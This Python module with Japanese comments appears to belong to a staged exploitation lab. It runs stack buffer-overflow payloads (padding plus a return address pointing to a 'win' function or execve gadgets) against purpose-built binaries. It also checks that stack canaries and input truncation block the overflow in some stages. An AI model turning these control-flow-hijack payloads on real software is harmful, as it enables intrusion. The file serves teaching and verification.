"""期待どおり動くかだけを見る段階（1 / 2 / 3 / 4 / 7 / 8 / 9）の中身。

段階ごとの違いは `registry.py` の期待値（バイナリ・ASLR・緩和策）で表す。
"""
from .common import *

from . import marker as stage_marker

from . import normalize
from .registry import LEVELS


def run_simple(level: int) -> bool:
    """段階の成否を返し、成功したら台帳のマーカーを出力する。

    verify.sh は「終了コード」ではなく「台帳の marker が出力に出たか」で判定するので、
    ここで必ず 1 行出す（Lv4/8/9 のように「攻撃が通らないことが成功」の段階は、
    これまで何も出力しておらず、判定が終了コード任せになっていた）。
    """
    ok = _run_simple(level)
    if ok:
        marker = LEVELS[normalize(level)].get("marker") or ""
        if marker:
            print(marker)
    return ok


def _run_simple(level: int) -> bool:
    e = LEVELS[normalize(level)]
    bin_name, use_aslr = e["binary"], e["aslr"]
    elf = ELF(binary(bin_name), checksec=False)

    if level == 8:
        # 番外: 溢れないことの確認。300 バイト流しても読み取りは 255 で切り詰められる。
        ok = True
        for size in (300, 4096):
            io = spawn(bin_name, no_aslr=not use_aslr)
            try:
                io.sendline(b"A" * size)
                io.shutdown("send")
                out = io.recvall(timeout=5).decode(errors="replace")
                st = io.poll()
            finally:
                io.close()
            lens = [ln.split()[0] for ln in out.splitlines() if ln.startswith("len=")]
            hit = "len=255" in out and st == 0
            log.info(f"{size} バイト -> exit={st} 読み取り {lens} 切り詰め={'あり' if hit else 'なし'}")
            ok = ok and hit
        log.info("Lv8: scanf(\"%255s\") は必ず 255 文字で止まる")
        return ok

    if level == 9:
        # 番外: カナリアが付かないことの確認（T74: 300B と 4096B の両方を見る）。
        # 300B は .bss 内に収まり exit 0、4096B は .bss 末尾を越えて未マップ域に当たり SIGSEGV(-11)。
        ok = True
        for size, want_st in ((300, 0), (4096, -11)):
            io = spawn(bin_name, no_aslr=not use_aslr)
            try:
                io.sendline(b"A" * size)
                io.shutdown("send")
                out = io.recvall(timeout=3)
                st = io.poll()
            finally:
                io.close()
            log.info(f"Lv9 ({size}B): exit status = {st}（期待値={want_st}）")
            if size == 300:
                print(out[-OUT_TAIL:].decode(errors="replace"))
            ok = ok and (st == want_st)
        return ok

    if level == 7:
        win = elf.symbols["win"]
        raw = p64(win)
        log.info(f"win = {win:#x}")
        if not clean(raw):
            log.failure("win のアドレスに空白バイトが入っている")
            return False
        io = spawn(bin_name, no_aslr=not use_aslr)
        try:
            io.sendline(b"A" * OFFSET + raw)
            io.shutdown("send")
            out = io.recvall(timeout=5).decode(errors="replace")
        finally:
            io.close()
        print(out[-OUT_TAIL:])
        return stage_marker(7) in out

    # 段階ごとの execve ガジェット（固有マーカーを出す）。Lv4 だけは canary で abort する前提のため共通ガジェットを使う。
    per_stage = f"gadget_exec_cmd_lv{level}" in elf.symbols
    if not per_stage and level != 4:
        log.failure(f"Lv{level}: 段階固有ガジェット gadget_exec_cmd_lv{level} が {bin_name} に無い")
        return False
    win = elf.symbols[f"gadget_exec_cmd_lv{level}"] if per_stage else elf.symbols["gadget_exec_cmd"]
    # 判定文字列は台帳（registry.py）が唯一の正（T69: 台帳外のフォールバック文字列を持たない）。
    mark = stage_marker(level)
    raw = p64(win)
    log.info(f"gadget_exec_cmd = {win:#x} (marker={mark})")

    io = spawn(bin_name, no_aslr=not use_aslr)
    try:
        io.sendline(b"A" * OFFSET + raw)
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
        st = io.poll()
    finally:
        io.close()

    if level == 4:
        print(out[-OUT_TAIL:])
        log.info(f"exit status = {st}")
        ok = st == -6 and "stack smashing" in out and "GADGET_EXEC_UNEXPECTED" not in out
        log.info("Lv4: 乗っ取り不可（カナリアで abort）" if ok else "Lv4: 想定と違う結果")
        return ok

    if not clean(raw):
        log.failure("ガジェットのアドレスに空白バイトが入っている")
        return False
    print(out[-OUT_TAIL:])
    return mark in out
